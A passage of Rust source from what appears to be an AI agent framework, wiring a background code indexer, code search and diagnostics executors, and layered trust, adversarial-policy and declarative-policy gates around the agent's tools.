        || std::env::current_dir().unwrap_or_default(),
        |p| p.canonicalize().unwrap_or_else(|_| p.to_path_buf()),
    )
}

pub(crate) async fn apply_code_indexer(
    full_config: &Config,
    qdrant_ops: Option<QdrantOps>,
    embed_provider: zeph_llm::any::AnyProvider,
    pool: zeph_db::DbPool,
    cli_mode: bool,
    status_tx: Option<zeph_llm::status::StatusSender>,
    supervisor: Option<zeph_common::TaskSupervisor>,
) -> CodeIndexerSetup {
    let config = &full_config.index;
    let status_tx = status_tx.map(|tx| tx.with_source(zeph_llm::status::StatusSource::Index));
    if !config.enabled {
        return (None, None);
    }

    let embedding_provider_name = config
        .embedding_provider
        .as_ref()
        .and_then(|p| p.as_non_empty())
        .map_or_default(str::to_owned);

    let init = async {
        let ops = qdrant_ops.ok_or_else(|| {
            anyhow::anyhow!("code index requires Qdrant backend (vector_backend = \"qdrant\")")
        })?;
        let store = CodeStore::with_ops(ops, pool);
        let provider_arc = std::sync::Arc::new(embed_provider);
        let base_indexer = CodeIndexer::new(
            store,
            provider_arc,
            IndexerConfig {
                concurrency: config.concurrency,
                batch_size: config.batch_size,
                memory_batch_size: config.memory_batch_size,
                max_file_bytes: config.max_file_bytes,
                embed_concurrency: config.embed_concurrency,
                embedding_provider: embedding_provider_name,
                initial_pass_batch_delay_ms: config.initial_pass_batch_delay_ms,
                ..IndexerConfig::default()
            },
        );
        // NOTE: intentionally NOT attaching the TaskSupervisor as BlockingSpawner for the
        // indexer's per-file chunk tasks. The supervisor's `spawn_blocking_named` wraps each
        // blocking task in a `tokio::spawn(async { semaphore.acquire().await; ... })` — with
        // 971+ files this queues up hundreds of async tasks competing with the agent turn
        // for tokio worker threads (#3357).
        // Plain `tokio::task::spawn_blocking` (the fallback when spawner = None) routes
        // CPU-heavy chunk work to the dedicated blocking thread pool, keeping async workers free.
        // TODO(#6935): re-enable via a lightweight atomic counter rather than BlockingSpawner
        // once the dependency cycle is resolved (#2961).
        let indexer = std::sync::Arc::new(base_indexer);
        anyhow::Ok(indexer)
    };

    match init.await {
        Ok(indexer) => {
            let (progress_tx, progress_rx) =
                tokio::sync::watch::channel(zeph_index::IndexProgress::default());
            let workspace_root = resolve_workspace_root(config);
            if cli_mode {
                spawn_index_progress_printer(progress_tx.subscribe());
            }
            spawn_background_indexer(
                indexer.clone(),
                workspace_root.clone(),
                progress_tx,
                cli_mode,
                status_tx.clone(),
                supervisor.clone(),
            );
            tracing::info!("code indexer started");
            let watcher = start_index_watcher(
                config.watch,
                &workspace_root,
                indexer,
                status_tx,
                supervisor,
            );
            (watcher, Some(progress_rx))
        }
        Err(e) => {
            tracing::warn!("code indexer initialization failed: {e:#}");
            (None, None)
        }
    }
}

fn spawn_index_progress_printer(mut rx: tokio::sync::watch::Receiver<zeph_index::IndexProgress>) {
    tokio::spawn(async move {
        // EXEMPT(#5143): single-use CLI printer, self-terminates after one eprintln; no supervisor needed
        while rx.changed().await.is_ok() {
            let p = rx.borrow_and_update().clone();
            if p.files_total > 0 {
                eprintln!(
                    "Indexing codebase in the background ({} files) — you can start chatting now.",
                    p.files_total
                );
                break;
            }
        }
    });
}

/// Spawn the background indexing task, optionally through the workspace `TaskSupervisor`.
///
/// # Scope note (AC1 partial — #2961)
///
/// The indexer launcher (`index_project`) is registered as a single `RunOnce` supervisor task
/// named `"index_project"`. Individual per-file chunk tasks inside `CodeIndexer` are **not**
/// registered with the supervisor because `zeph-core` depends on `zeph-index` (creating a cycle
/// if `zeph-index` were to import `zeph-core`). AC1 is therefore narrowed to
/// "indexer launch is visible in the supervisor registry" rather than
/// "per-file chunk tasks are visible". A follow-up issue should track full chunk-level
/// visibility once the dependency cycle is resolved upstream.
fn spawn_background_indexer(
    indexer: std::sync::Arc<CodeIndexer>,
    root: std::path::PathBuf,
    progress_tx: tokio::sync::watch::Sender<zeph_index::IndexProgress>,
    cli_mode: bool,
    status_tx: Option<zeph_llm::status::StatusSender>,
    supervisor: Option<zeph_common::TaskSupervisor>,
) {
    if let Some(tx) = status_tx {
        spawn_index_progress_status_forwarder(progress_tx.subscribe(), tx, supervisor.clone());
    }

    let fut = async move {
        match indexer.index_project(&root, Some(&progress_tx)).await {
            Ok(report) => {
                tracing::info!(
                    files = report.files_indexed,
                    chunks = report.chunks_created,
                    ms = report.duration_ms,
                    "project indexed"
                );
                if cli_mode {
                    eprintln!(
                        "Codebase indexed: {} files, {} chunks ({}s) — code search is ready.",
                        report.files_indexed,
                        report.chunks_created,
                        report.duration_ms / 1000,
                    );
                }
            }
            Err(e) => tracing::warn!("background indexing failed: {e:#}"),
        }
    };
    if let Some(sup) = supervisor {
        // Wrap the one-shot future in Arc<parking_lot::Mutex<Option<_>>> so the Fn factory
        // can hand it off on the first (and only) call. RunOnce tasks are never restarted,
        // so take() will be Some exactly once.
        let fut_cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(fut)));
        sup.spawn(zeph_common::TaskDescriptor {
            name: "index_project",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                let f = fut_cell.lock().take();
                async move {
                    if let Some(f) = f {
                        f.await;
                    } else {
                        tracing::warn!(
                            "index_project RunOnce factory called after handoff — \
                             task will not restart; this indicates a policy misconfiguration"
                        );
                    }
                }
            },
        });
    } else {
        tokio::spawn(fut); // EXEMPT(#5143): no-supervisor fallback for spawn_background_indexer — None branch
    }
}

/// Forward `IndexProgress` updates to `status_tx` during the initial full-repo pass, so TUI,
/// Telegram, and Discord all see the same "Indexing repository…" signal (CLI additionally gets
/// `spawn_index_progress_printer`'s one-shot eprintln, kept separate for its own convention).
fn spawn_index_progress_status_forwarder(
    mut progress_rx: tokio::sync::watch::Receiver<zeph_index::IndexProgress>,
    status_tx: zeph_llm::status::StatusSender,
    supervisor: Option<zeph_common::TaskSupervisor>,
) {
    let fut = async move {
        let mut status: Option<zeph_llm::status::StatusScope> = None;
        while progress_rx.changed().await.is_ok() {
            let p = progress_rx.borrow_and_update().clone();
            if p.files_total == 0 {
                continue;
            }
            let text = format!(
                "Indexing repository… ({}/{} files)",
                p.files_done, p.files_total
            );
            match &status {
                Some(scope) => scope.update(text),
                None => status = Some(status_tx.scope(text)),
            }
            if p.files_done >= p.files_total {
                drop(status.take());
                let _ = status_tx.notice("Indexing complete");
                break;
            }
        }
    };
    if let Some(sup) = supervisor {
        let fut_cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(fut)));
        sup.spawn(zeph_common::TaskDescriptor {
            name: "index_project_progress",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                let f = fut_cell.lock().take();
                async move {
                    if let Some(f) = f {
                        f.await;
                    }
                }
            },
        });
    } else {
        tokio::spawn(fut); // EXEMPT(#5143): no-supervisor fallback, mirrors spawn_background_indexer's None branch
    }
}

fn start_index_watcher(
    watch: bool,
    root: &std::path::Path,
    indexer: std::sync::Arc<CodeIndexer>,
    status_tx: Option<zeph_llm::status::StatusSender>,
    supervisor: Option<zeph_common::TaskSupervisor>,
) -> Option<IndexWatcher> {
    if !watch {
        return None;
    }
    match IndexWatcher::start(root, indexer, status_tx, supervisor) {
        Ok(w) => {
            tracing::info!("index watcher started");
            Some(w)
        }
        Err(e) => {
            tracing::warn!("index watcher failed to start: {e:#}");
            None
        }
    }
}

pub(crate) fn apply_code_retrieval<C: Channel>(agent: Agent<C>, config: &IndexConfig) -> Agent<C> {
    if !config.enabled {
        return agent;
    }

    // When mcp_enabled, skip static repo-map injection and register IndexMcpServer instead.
    if config.mcp_enabled {
        if config.repo_map_tokens > 0 {
            tracing::warn!(
                "index.repo_map_tokens is set but index.mcp_enabled=true — \
                 static repo-map injection is disabled; use IndexMcpServer tools instead"
            );
        }
        agent.with_index_mcp_server(resolve_workspace_root(config))
    } else if config.repo_map_tokens > 0 {
        agent.with_repo_map(config.repo_map_tokens, config.repo_map_ttl_secs)
    } else {
        agent
    }
}

/// Construct a [`zeph_index::retriever::CodeRetriever`] and wire it onto the agent so
/// automatic code RAG context injection returns results on every agent turn.
///
/// Returns the agent unchanged when any of:
/// - `config.enabled = false`
/// - `config.mcp_enabled = true` (MCP pull-based mode replaces static injection)
/// - `qdrant_ops.is_none()` (no vector backend available)
/// - `config.budget_ratio <= 0.0`
pub(crate) fn apply_code_rag_retriever<C: Channel>(
    agent: zeph_core::agent::Agent<C>,
    config: &IndexConfig,
    qdrant_ops: Option<QdrantOps>,
    provider: zeph_llm::any::AnyProvider,
    pool: zeph_db::DbPool,
) -> zeph_core::agent::Agent<C> {
    if !config.enabled || config.budget_ratio <= 0.0 {
        return agent;
    }
    if config.mcp_enabled {
        tracing::debug!("code RAG retriever skipped: mcp_enabled=true, using MCP pull-based mode");
        return agent;
    }
    let Some(ops) = qdrant_ops else {
        tracing::debug!("code RAG retriever skipped: no qdrant ops");
        return agent;
    };

    let store = CodeStore::with_ops(ops, pool);
    let embedding_provider_name = config
        .embedding_provider
        .as_ref()
        .and_then(|p| p.as_non_empty())
        .map_or_default(str::to_owned);
    let retrieval_config = zeph_index::retriever::RetrievalConfig {
        max_chunks: config.max_chunks,
        score_threshold: config.score_threshold,
        budget_ratio: config.budget_ratio,
        embedding_provider: embedding_provider_name,
        ..zeph_index::retriever::RetrievalConfig::default()
    };
    let retriever = std::sync::Arc::new(zeph_index::retriever::CodeRetriever::new(
        store,
        std::sync::Arc::new(provider),
        retrieval_config,
    ));
    tracing::info!(
        max_chunks = config.max_chunks,
        score_threshold = config.score_threshold,
        budget_ratio = config.budget_ratio,
        "code RAG retriever wired"
    );
    agent.with_code_retriever(retriever)
}

pub(crate) fn build_search_code_executor(
    config: &Config,
    qdrant_ops: Option<QdrantOps>,
    provider: zeph_llm::any::AnyProvider,
    pool: zeph_db::DbPool,
    mcp_manager: Option<Arc<zeph_mcp::McpManager>>,
) -> Option<SearchCodeExecutor> {
    if !config.index.search_enabled {
        return None;
    }

    let allowed_paths = config
        .tools
        .shell
        .allowed_paths
        .iter()
        .map(PathBuf::from)
        .collect::<Vec<_>>();
    let mut executor = SearchCodeExecutor::new(allowed_paths);

    if let Some(ops) = qdrant_ops {
        let backend = SemanticCodeSearch {
            store: CodeStore::with_ops(ops, pool),
            provider: Arc::new(provider),
            score_threshold: config.index.score_threshold,
        };
        executor = executor.with_semantic_backend(Arc::new(backend));
    }

    if let Some(manager) = mcp_manager
        && let Some(server_id) = resolve_search_lsp_server_id(config)
        && manager.is_server_connected(&server_id)
    {
        let backend = McpCodeSearch { manager, server_id };
        executor = executor.with_lsp_backend(Arc::new(backend));
    }

    Some(executor)
}

/// Builds the `DiagnosticsExecutor` for the `diagnostics` tool, sandboxed to the same
/// `tools.shell.allowed_paths` as `FileExecutor` and `SearchCodeExecutor`. Reuses
/// `tools.shell.timeout` to bound the `cargo check`/`cargo clippy` subprocess — the same
/// existing knob users already tune for long-running shell commands, rather than
/// introducing a separate `tools.diagnostics.*` config surface for one field.
pub(crate) fn build_diagnostics_executor(config: &Config) -> zeph_tools::DiagnosticsExecutor {
    let allowed_paths = config
        .tools
        .shell
        .allowed_paths
        .iter()
        .map(PathBuf::from)
        .collect::<Vec<_>>();
    zeph_tools::DiagnosticsExecutor::new(allowed_paths)
        .with_timeout(std::time::Duration::from_secs(config.tools.shell.timeout))
}

/// Builds the `get_current_time` tool executor (#6361), backed by `clock`.
///
/// Production entry points must pass the SAME `Arc<dyn ClockSource>` used to populate
/// `RuntimeConfig.clock` (see `Agent::with_clock`), so the on-demand tool (D1) and the
/// periodic time-reminder injection (D2) always agree on "now" — required for a future
/// reproducible-run harness that freezes the clock (mirrors Codex `clock_source`). Tests that
/// don't care about clock sharing can pass a fresh `Arc::new(zeph_common::SystemClock)`.
pub(crate) fn build_time_executor(
    clock: Arc<dyn zeph_common::ClockSource>,
) -> zeph_tools::GetCurrentTimeExecutor {
    zeph_tools::GetCurrentTimeExecutor::new(clock)
}

/// Assembles the `file -> shell -> scrape -> cwd -> diagnostics -> get_current_time`
/// composite tool chain shared by all three live entry points (CLI's [`build_tool_setup`],
/// `acp.rs`'s `spawn_acp_agent`, `daemon.rs`'s `run_daemon`) and the #5578 dispatch-reachability
/// tests. Pinning the nesting order in one function means a future reorder or drop of
/// one of these executors in production is caught by every caller — including the
/// tests — instead of a hand-copied test chain silently going stale.
///
/// Generic over the shell/scrape/file executor types so each entry point can pass in
/// its own already-customized executors (audit logging, OS sandbox, task supervisor,
/// egress config, etc. attached via their builder methods beforehand) without this
/// function needing to know about any of that; the tests pass in bare/default ones.
/// `time_executor` (#6361) is caller-constructed via [`build_time_executor`] so production
/// entry points can share one clock `Arc` with `RuntimeConfig.clock` (see that function's
/// doc); test call sites that don't need a shared clock pass
/// `zeph_tools::GetCurrentTimeExecutor::default()`.
#[expect(
    clippy::type_complexity,
    reason = "concrete nested CompositeExecutor chain type mirrors the production wiring \
              exactly; the whole point of this helper is pinning down that exact static \
              chain shape, so hiding it behind a boxed/dyn return would defeat it"
)]
pub(crate) fn build_base_executor_chain<F, S, W>(
    file_executor: F,
    shell_executor: S,
    scrape_executor: W,
    diagnostics_executor: zeph_tools::DiagnosticsExecutor,
    time_executor: zeph_tools::GetCurrentTimeExecutor,
    cwd_allowed_paths: Vec<PathBuf>,
) -> zeph_tools::CompositeExecutor<
    F,
    zeph_tools::CompositeExecutor<
        S,
        zeph_tools::CompositeExecutor<
            W,
            zeph_tools::CompositeExecutor<
                zeph_tools::SetCwdExecutor,
                zeph_tools::CompositeExecutor<
                    zeph_tools::DiagnosticsExecutor,
                    zeph_tools::GetCurrentTimeExecutor,
                >,
            >,
        >,
    >,
>
where
    F: zeph_tools::ToolExecutor,
    S: zeph_tools::ToolExecutor,
    W: zeph_tools::ToolExecutor,
{
    zeph_tools::CompositeExecutor::new(
        file_executor,
        zeph_tools::CompositeExecutor::new(
            shell_executor,
            zeph_tools::CompositeExecutor::new(
                scrape_executor,
                zeph_tools::CompositeExecutor::new(
                    zeph_tools::SetCwdExecutor::new(cwd_allowed_paths),
                    zeph_tools::CompositeExecutor::new(diagnostics_executor, time_executor),
                ),
            ),
        ),
    )
}

/// Assembles the `file -> scrape -> cwd -> diagnostics -> get_current_time` composite chain —
/// identical to [`build_base_executor_chain`] but *without* the `shell` slot.
///
/// Used by entry points where `ShellExecutor` must be rebuilt fresh per session instead of
/// shared connection/server-wide, so each session gets its own [`zeph_tools::RiskChainAccumulator`]
/// (#6588: ACP's `spawn_acp_agent`, serve's per-session agent factory — both genuinely
/// multi-session-per-process). The caller composes the returned chain with a fresh
/// per-session `ShellExecutor` as an *outer* layer:
/// `CompositeExecutor::new(fresh_shell_executor, DynExecutor(Arc::new(this)))`. Note the
/// resulting nesting order (shell outermost) differs from [`build_base_executor_chain`]'s
/// (file outermost) — harmless, since `CompositeExecutor` dispatches by unique tool name, not
/// slot order.
///
/// CLI (`runner.rs`) and the daemon (`daemon.rs`) are single-session-per-process, so a shared
/// `ShellExecutor` built once is already correct there — they use
/// [`build_base_executor_chain`] directly instead of this function.
#[cfg(feature = "acp")]
#[expect(
    clippy::type_complexity,
    reason = "concrete nested CompositeExecutor chain type mirrors build_base_executor_chain's \
              rationale — pinning the exact static chain shape is the point of this helper"
)]
pub(crate) fn build_shared_base_chain_without_shell<F, W>(
    file_executor: F,
    scrape_executor: W,
    diagnostics_executor: zeph_tools::DiagnosticsExecutor,
    time_executor: zeph_tools::GetCurrentTimeExecutor,
    cwd_allowed_paths: Vec<PathBuf>,
) -> zeph_tools::CompositeExecutor<
    F,
    zeph_tools::CompositeExecutor<
        W,
        zeph_tools::CompositeExecutor<
            zeph_tools::SetCwdExecutor,
            zeph_tools::CompositeExecutor<
                zeph_tools::DiagnosticsExecutor,
                zeph_tools::GetCurrentTimeExecutor,
            >,
        >,
    >,
>
where
    F: zeph_tools::ToolExecutor,
    W: zeph_tools::ToolExecutor,
{
    zeph_tools::CompositeExecutor::new(
        file_executor,
        zeph_tools::CompositeExecutor::new(
            scrape_executor,
            zeph_tools::CompositeExecutor::new(
                zeph_tools::SetCwdExecutor::new(cwd_allowed_paths),
                zeph_tools::CompositeExecutor::new(diagnostics_executor, time_executor),
            ),
        ),
    )
}

/// Wraps `base` with the runtime-gated `web_search` tool (spec 006-1-web-search) as an
/// outer composite layer, so the fixed nested type of [`build_base_executor_chain`] and
/// its many test callers never need to know about `web_search`'s presence.
///
/// `search_executor` is `None` when the tool is disabled
/// or its backend fails to construct — in that case this layer is a pure pass-through
/// (`Ok(None)`/empty tool definitions), identical to `base` alone.
pub(crate) fn with_search_executor<B: zeph_tools::ToolExecutor>(
    base: B,
    search_executor: Option<zeph_tools::WebSearchExecutor>,
) -> zeph_tools::CompositeExecutor<zeph_tools::OptionalExecutor<zeph_tools::WebSearchExecutor>, B> {
    zeph_tools::CompositeExecutor::new(zeph_tools::OptionalExecutor(search_executor), base)
}

/// Wraps a fully-composed tool-executor tree in the single outermost `TrustGateExecutor`
/// gate shared by every agent entry point (CLI, ACP, daemon).
///
/// `inner` must already contain the ENTIRE tool-executor composition for the run — base
/// chain, MCP, search, skill loader/invoke, memory, overflow. Wrapping only a sub-tree (as
/// ACP and daemon used to do before #5611) lets tools composed outside the wrap bypass
/// Quarantine/Blocked enforcement entirely, since `TrustGateExecutor::check_trust` only runs
/// for calls that dispatch through the gate itself.
///
/// `mcp_tool_ids` is the registry handle published by the session's single MCP tool-list writer
/// (`McpToolListWriter::ids_handle`): the gate denies every MCP-sourced tool under Quarantine
/// by reading it live, so servers connected after startup are covered.
///
/// `turn_trust_floor` seeds the gate's per-turn trust floor (#6701). Pass the same handle
/// returned by [`build_skill_executors`] so `TrustGateExecutor` and `SkillTrustGate` (via
/// `SkillLoaderExecutor`/`SkillInvokeExecutor`) share the identical cell — a call site with
/// no skill-executor counterpart to share with may pass a fresh
/// `zeph_common::TurnTrustFloor::default()`.
pub(crate) fn apply_common_tool_gating(
    inner: zeph_tools::DynExecutor,
    permission_policy: &zeph_tools::PermissionPolicy,
    turn_trust_floor: zeph_common::TurnTrustFloor,
    mcp_tool_ids: zeph_tools::McpToolIdsHandle,
) -> zeph_tools::DynExecutor {
    apply_tool_gating_in_directory(
        inner,
        permission_policy,
        turn_trust_floor,
        mcp_tool_ids,
        None,
    )
}

/// [`apply_common_tool_gating`] for a session whose `tool_directory` tools resolve relative paths
/// against a directory of their own, such as the IDE file tools of an ACP session.
pub(crate) fn apply_tool_gating_in_directory(
    inner: zeph_tools::DynExecutor,
    permission_policy: &zeph_tools::PermissionPolicy,
    turn_trust_floor: zeph_common::TurnTrustFloor,
    mcp_tool_ids: zeph_tools::McpToolIdsHandle,
    tool_directory: Option<zeph_tools::ToolDirectory>,
) -> zeph_tools::DynExecutor {
    let mut gated = zeph_tools::TrustGateExecutor::new(inner, permission_policy.clone())
        .with_trust_floor(turn_trust_floor)
        .with_mcp_tool_ids(mcp_tool_ids);
    if let Some(directory) = tool_directory {
        gated = gated.with_tool_directory(directory);
    }
    zeph_tools::DynExecutor(Arc::new(gated))
}

/// Test helper: the registry handle of a fresh single-writer tool list seeded with `tools`.
#[cfg(test)]
pub(crate) fn mcp_ids_handle_for(tools: &[zeph_mcp::McpTool]) -> zeph_tools::McpToolIdsHandle {
    zeph_mcp::McpToolList::new(tools.to_vec()).0.ids_handle()
}

/// Immutable, cheaply-`Clone`able pieces needed to build the declarative-policy and
/// adversarial-policy gates — the output of [`build_policy_gate_pieces`], consumed by
/// [`apply_policy_gate_chain`].
///
/// `Default` produces the "no gates configured" state (every field `None`), used by test
/// fixtures (e.g. `serve/agent_factory.rs`'s `ServeAgentDeps` literals) that don't exercise
/// policy/adversarial gating — with all-`None` pieces, [`apply_policy_gate_chain`] is a no-op
/// pass-through and only the unconditional `TrustGateExecutor` wrap applies.
#[derive(Clone, Default)]
pub(crate) struct PolicyGatePieces {
    pub(crate) policy_enforcer: Option<Arc<zeph_tools::PolicyEnforcer>>,
    pub(crate) adversarial_validator: Option<Arc<zeph_tools::PolicyValidator>>,
    pub(crate) adversarial_llm_client: Option<Arc<dyn zeph_tools::PolicyLlmClient>>,
    /// Adversarial-gate runtime info for `/adversarial-policy` (only `runner.rs` reads it);
    /// populated unconditionally whenever the adversarial gate is enabled since it is plain
    /// data with no side effects, so entry points that ignore it are unaffected.
    pub(crate) adv_policy_info: Option<zeph_core::AdversarialPolicyInfo>,
    /// `true` when `[tools.policy]`/`[tools.authorization]` was actually enabled by config
    /// (the same `effective_policy.enabled` check `build_policy_gate_pieces` uses to decide
    /// whether to attempt compilation at all) — regardless of whether that compile succeeded.
    /// Lets a caller distinguish "`policy_enforcer` is None because compile failed" from
    /// "`policy_enforcer` is None because no policy was configured" (#6008): only `serve/deps.rs`
    /// currently reads this, to abort startup fail-closed on a real compile failure while
    /// staying fail-open when policy is legitimately absent. All other call sites (`runner.rs`,
    /// `acp.rs`, `daemon.rs`) ignore this field and keep their existing fail-open behavior.
    ///
    /// Only read from `src/serve/deps.rs`, which is gated behind `#[cfg(feature = "session")]`
    /// (`src/main.rs`) — feature bundles that don't pull in `session` (e.g. `ide`, `chat`,
    /// `bench`) never compile that reader, so this field is otherwise genuinely dead code there.
    #[cfg_attr(
        not(feature = "session"),
        expect(
            dead_code,
            reason = "Session builds read this field when assembling persisted agent state."
        )
    )]
    pub(crate) policy_configured: bool,
}

/// Reads the adversarial policy file, refusing paths that resolve outside the project root.
async fn load_adversarial_policies(path: String) -> std::io::Result<Vec<String>> {
    // SEC-01: canonicalize + boundary check matching load_policy_file() in policy.rs — prevents
    // symlink attacks exfiltrating arbitrary files via the policy LLM.
    tokio::task::spawn_blocking(move || {
        let canonical = std::fs::canonicalize(&path)?;
        let canonical_base = std::env::current_dir().and_then(std::fs::canonicalize)?;
        if !canonical.starts_with(&canonical_base) {
            return Err(std::io::Error::new(
                std::io::ErrorKind::PermissionDenied,
                "adversarial policy file escapes project root",
            ));
        }
        let content = std::fs::read_to_string(&canonical)?;
        Ok(zeph_tools::parse_policy_lines(&content))
    })
    .await
    .unwrap_or_else(|e| Err(std::io::Error::other(e)))
}

/// Builds the adversarial-policy validator/LLM-client pair (and the `/adversarial-policy`
/// status snapshot), or `(None, None, None)` when `[tools.adversarial_policy]` is disabled —
/// extracted from [`build_policy_gate_pieces`] to stay under clippy's `too_many_lines`.
///
/// A policy file that cannot be loaded yields a validator that fails every check (honouring
/// `fail_open`); provider resolution falls back to `default_provider` with a warning.
async fn build_adversarial_gate_pieces(
    config: &Config,
    default_provider: &zeph_llm::any::AnyProvider,
    usage_queue: &zeph_core::UsageQueue,
) -> (
    Option<Arc<zeph_tools::PolicyValidator>>,
    Option<Arc<dyn zeph_tools::PolicyLlmClient>>,
    Option<zeph_core::AdversarialPolicyInfo>,
) {
    if !config.tools.adversarial_policy.enabled {
        return (None, None, None);
    }

    let adv_cfg = &config.tools.adversarial_policy;
    // `None` means a configured policy file failed to load, which must not look like "no policies".
    let policies: Option<Vec<String>> = match adv_cfg.policy_file {
        Some(ref path) => match load_adversarial_policies(path.clone()).await {
            Ok(lines) => Some(lines),
            Err(e) => {
                tracing::error!(
                    path = %path,
                    fail_open = adv_cfg.fail_open,
                    "adversarial policy: failed to load policy file, tool calls will be {}: {e}",
                    if adv_cfg.fail_open { "allowed" } else { "denied" }
                );
                None
            }
        },
        None => Some(Vec::new()),
    };

    if policies.as_ref().is_some_and(Vec::is_empty) {
        tracing::warn!("adversarial policy enabled but no policies loaded; gate is a no-op");
    }

    let policy_count = policies.as_ref().map(Vec::len);

    // Resolve the policy provider before the timeout: when `timeout_ms` is unset, the
    // effective timeout is scaled by the resolved provider's kind (local vs cloud) —
    // see #5870.
    let (policy_provider, resolved_provider_name) = if adv_cfg.policy_provider.is_empty() {
        let name = default_provider.name().to_string();
        (default_provider.clone(), name)
    } else {
        match crate::bootstrap::create_named_provider(adv_cfg.policy_provider.as_str(), config) {
            Ok(p) => {
                let name = p.name().to_string();
                (p, name)
            }
            Err(e) => {
                tracing::warn!(
                    provider = %adv_cfg.policy_provider,
                    error = %e,
                    "adversarial policy provider resolution failed, using primary"
                );
                let name = default_provider.name().to_string();
                (default_provider.clone(), name)
            }
        }
    };

    let timeout_ms = adv_cfg.timeout_ms.unwrap_or_else(|| {
        zeph_config::tools::adversarial_timeout_for_provider_kind(
            policy_provider.provider_kind_str(),
        )
    });
    let timeout = std::time::Duration::from_millis(timeout_ms);
    let exempt_tools = adv_cfg.exempt_tools.clone();
    let validator = Arc::new(match policies {
        Some(policies) => {
            zeph_tools::PolicyValidator::new(policies, timeout, adv_cfg.fail_open, exempt_tools)
        }
        None => zeph_tools::PolicyValidator::load_failed(timeout, adv_cfg.fail_open, exempt_tools),
    });

    let info = zeph_core::AdversarialPolicyInfo {
        provider: resolved_provider_name,
        policy_count,
        fail_open: adv_cfg.fail_open,
        timeout_ms,
    };

    let llm_client: Arc<dyn zeph_tools::PolicyLlmClient> = Arc::new(AdversarialPolicyLlmAdapter {
        provider: usage_queue.meter(policy_provider, zeph_memory::UsageSource::Background),
    });

    (Some(validator), Some(llm_client), Some(info))
}

/// Async prep for the shared policy/adversarial-policy gate pair (#5886): moves the
/// policy-file load, provider resolution, and `PolicyValidator`/`AdversarialPolicyLlmAdapter`/
/// `PolicyEnforcer` construction that used to be verbatim-triplicated across `runner.rs`,
/// `acp.rs`, and `daemon.rs` into one place, so a future ordering/fail-open fix (like #5881)
/// only needs to land once.
///
/// Fail-open/fail-closed behavior is preserved exactly:
/// - an adversarial policy file that fails to load is not a startup error: every non-exempt call
///   is then denied, unless `fail_open` allows it (#7365);
/// - adversarial policy-provider resolution falls back to `default_provider` with a warning;
/// - `PolicyEnforcer::compile` failure disables declarative policy enforcement (fail-open),
///   logged via `tracing::error!`.
pub(crate) async fn build_policy_gate_pieces(
    config: &Config,
    default_provider: &zeph_llm::any::AnyProvider,
    usage_queue: &zeph_core::UsageQueue,
) -> PolicyGatePieces {
    let (adversarial_validator, adversarial_llm_client, adv_policy_info) =
        build_adversarial_gate_pieces(config, default_provider, usage_queue).await;

    // Merge authorization rules into policy: policy.rules evaluated first (first-match-wins),
    // then authorization.rules appended after.
    let effective_policy =
        if config.tools.authorization.enabled && !config.tools.authorization.rules.is_empty() {
            let mut merged = config.tools.policy.clone();
            merged
                .rules
                .extend(config.tools.authorization.rules.clone());
            merged.enabled = true;
            merged
        } else {
            config.tools.policy.clone()
        };
    let policy_configured = effective_policy.enabled;
    let policy_enforcer = if effective_policy.enabled {
        match zeph_tools::PolicyEnforcer::compile(&effective_policy) {
            Ok(enforcer) => Some(Arc::new(enforcer)),
            Err(e) => {
                tracing::error!("failed to compile policy rules, policy enforcement disabled: {e}");
                None
            }
        }
    } else {
        None
    };

    PolicyGatePieces {
        policy_enforcer,
        adversarial_validator,
        adversarial_llm_client,
        adv_policy_info,
        policy_configured,
    }
}

/// Wraps a trust-gated executor in the shared adversarial-policy / declarative-policy gate
/// pair — outermost first: `PolicyGateExecutor -> AdversarialPolicyGateExecutor -> trust_gated`
/// — consuming the pieces [`build_policy_gate_pieces`] built. A `None` piece skips that gate
/// entirely (fail-open, matching `runner.rs`/`acp.rs`/`daemon.rs`'s existing behavior when the
/// corresponding config is disabled or failed to compile/load).
///
/// `trajectory` doubles as the #5958 `TrajectorySentinel` seam: `runner.rs` passes
/// `Some((&trajectory_risk_slot, &trajectory_signal_queue))` today (spec-050); other entry
/// points pass `None` until a future PR wires trajectory risk into them, with no signature
/// change required.
pub(crate) fn apply_policy_gate_chain(
    trust_gated: zeph_tools::DynExecutor,
    pieces: &PolicyGatePieces,
    audit_logger: Option<&Arc<zeph_tools::AuditLogger>>,
    trajectory: Option<(
        &zeph_tools::TrajectoryRiskSlot,
        &zeph_tools::RiskSignalQueue,
    )>,
    mcp_tool_ids: &zeph_tools::McpToolIdsHandle,
) -> zeph_tools::DynExecutor {
    let adversarial_gated: zeph_tools::DynExecutor = if let (Some(validator), Some(llm_client)) = (
        pieces.adversarial_validator.as_ref(),
        pieces.adversarial_llm_client.as_ref(),
    ) {
        let mut gate = zeph_tools::AdversarialPolicyGateExecutor::new(
            trust_gated,
            Arc::clone(validator),
            Arc::clone(llm_client),
        );
        if let Some(audit) = audit_logger {
            gate = gate.with_audit(Arc::clone(audit));
        }
        zeph_tools::DynExecutor(Arc::new(gate))
    } else {
        trust_gated
    };

    if let Some(enforcer) = pieces.policy_enforcer.as_ref() {
        let policy_context = Arc::new(RwLock::new(zeph_tools::PolicyContext {
            trust_level: zeph_common::SkillTrustLevel::Trusted,
            env: std::env::vars().collect(),
        }));
        let mut gate = zeph_tools::PolicyGateExecutor::new(
            adversarial_gated,
            Arc::clone(enforcer),
            policy_context,
        )
        .with_mcp_tool_ids(mcp_tool_ids.clone());
        if let Some(audit) = audit_logger {
            gate = gate.with_audit(Arc::clone(audit));
        }
        if let Some((slot, queue)) = trajectory {
            gate = gate
                .with_trajectory_risk(Arc::clone(slot))
                .with_signal_queue(Arc::clone(queue));
        }
        zeph_tools::DynExecutor(Arc::new(gate))
    } else {
        adversarial_gated
    }
}

/// Builds the [`zeph_core::ProviderConfigSnapshot`] passed to `AgentBuilder::with_provider_pool`
/// by every agent entry point (CLI, ACP, daemon).
///
/// Centralizes the provider-secret and embedding-model extraction from `config.secrets` /
/// `config.timeouts` / `config.llm` so a populated snapshot reaches `resolve_background_provider`
/// from all three sites — an empty snapshot broke background-provider lookups (#5450).
pub(crate) fn build_provider_config_snapshot(config: &Config) -> zeph_core::ProviderConfigSnapshot {
    zeph_core::ProviderConfigSnapshot {
        claude_api_key: config
            .secrets
            .claude_api_key
            .as_ref()
            .map(|s| s.expose().to_owned()),
        openai_api_key: config
            .secrets
            .openai_api_key
            .as_ref()
            .map(|s| s.expose().to_owned()),
        gemini_api_key: config
            .secrets
            .gemini_api_key
